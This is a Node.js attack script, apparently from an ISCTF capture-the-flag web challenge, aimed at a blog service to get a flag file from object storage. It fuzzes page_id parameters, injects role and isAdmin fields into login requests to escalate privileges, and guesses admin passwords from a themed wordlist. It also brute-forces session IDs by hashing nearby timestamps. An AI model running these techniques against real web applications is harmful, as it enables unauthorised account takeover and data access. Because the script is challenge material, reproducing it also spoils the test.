import { BASE, req, login, register, posts, me } from './cli.mjs';
import crypto from 'node:crypto';

const cos = (sid, path = '/cos/blog-assets-1250000000/flag-part2.txt', extra = {}) =>
  req(path, { sid, ...extra });

console.log('=== 1) / response headers ===');
{
  const r = await req('/');
  console.log('status', r.status);
  for (const [k, v] of Object.entries(r.headers)) console.log('  ', k, '=', v);
}

console.log('\n=== 2) /api/posts param variants ===');
{
  const u = 'p41a' + Math.random().toString(36).slice(2, 7);
  const l = await login(u, 'p').catch(() => null);
  const reg = await register(u, 'Passw0rd!');
  const sid = reg.sid || (l && l.sid);
  for (const p of ['/api/posts', '/api/posts?page_id=', '/api/posts?page_id=MQ', '/api/posts?page_id=MQ==', '/api/posts?page_id=MjAyNg']) {
    const r = await req(p, { sid });
    console.log(' ', p.padEnd(38), r.status, (r.text || '').slice(0, 120).replace(/\n/g, ' '));
  }
}

console.log('\n=== 3) login with role fields in body (own account) ===');
{
  const u = 'p41b' + Math.random().toString(36).slice(2, 7);
  await register(u, 'Passw0rd!');
  const variants = [
    { role: 'admin' },
    { Role: 'admin' },
    { ROLE: 'admin' },
    { isAdmin: true },
    { IsAdmin: true },
    { admin: true },
    { level: 999 },
    { user: { role: 'admin' } },
  ];
  for (const v of variants) {
    const r = await req('/api/login', { method: 'POST', body: JSON.stringify({ username: u, password: 'Passw0rd!', ...v }) });
    let sid = null;
    const sc = r.headers['set-cookie'];
    if (sc) { const m = /sid=([0-9a-f]{32})/.exec(sc); if (m) sid = m[1]; }
    let m = null, c = null;
    if (sid) { m = await me(sid); c = await cos(sid); }
    console.log(' ', JSON.stringify(v).padEnd(32), r.status, 'me=' + JSON.stringify(m && m.json), 'cos=' + (c && c.status));
  }
}

console.log('\n=== 4) 站主 / admin with flag-derived & themed passwords ===');
{
  const cands = [
    '83e2c9514209f', 'ISCTF{83e2c9514209f', 'ISCTF', 'isctf', 'ISCTF2026', 'isctf2026',
    '碎碎念', 'suisuinian', 'ssn2026', 'blog-assets-1250000000', 'flag-part2',
    'coinsheep', 'coinsheep2026', 'Coinsheep@2026', 'coin', 'sheep',
    '', ' ', 'admin', 'password', '123456', 'null', 'undefined',
  ];
  for (const uname of ['站主', 'admin', 'administrator', 'root']) {
    for (const p of cands) {
      const r = await req('/api/login', { method: 'POST', body: JSON.stringify({ username: uname, password: p }) });
      if (r.status === 200) {
        console.log('  HIT', JSON.stringify(uname), JSON.stringify(p), r.text);
        const sc = r.headers['set-cookie']; const m = /sid=([0-9a-f]{32})/.exec(sc || '');
        if (m) { console.log('   me=', JSON.stringify((await me(m[1])).json)); console.log('   cos=', (await cos(m[1])).status); }
      } else if (r.status !== 401) {
        console.log('  odd', JSON.stringify(uname), JSON.stringify(p), r.status, r.text);
      }
    }
  }
  console.log('  (only non-401 shown above)');
}

console.log('\n=== 5) sid md5 of common time representations (own sid) ===');
{
  const u = 'p41c' + Math.random().toString(36).slice(2, 7);
  const reg = await register(u, 'Passw0rd!');
  const sid = reg.sid;
  const now = Date.now();
  console.log('  own sid =', sid);
  let found = null;
  for (let d = -8000; d <= 8000; d++) {
    const t = now + d;
    const reps = [
      String(t), String(Math.floor(t / 1000)), String(t * 1000000),
      new Date(t).toISOString(), new Date(t).toUTCString(), (t / 1000).toFixed(3),
    ];
    for (const s of reps) {
      for (const h of ['md5', 'sha1', 'sha256']) {
        const out = crypto.createHash(h).update(s).digest('hex');
        if (out.slice(0, 32) === sid) { found = [h, s]; break; }
      }
      if (found) break;
    }
    if (found) break;
  }
  console.log('  time-derived sid match:', found ? JSON.stringify(found) : 'NONE');
}
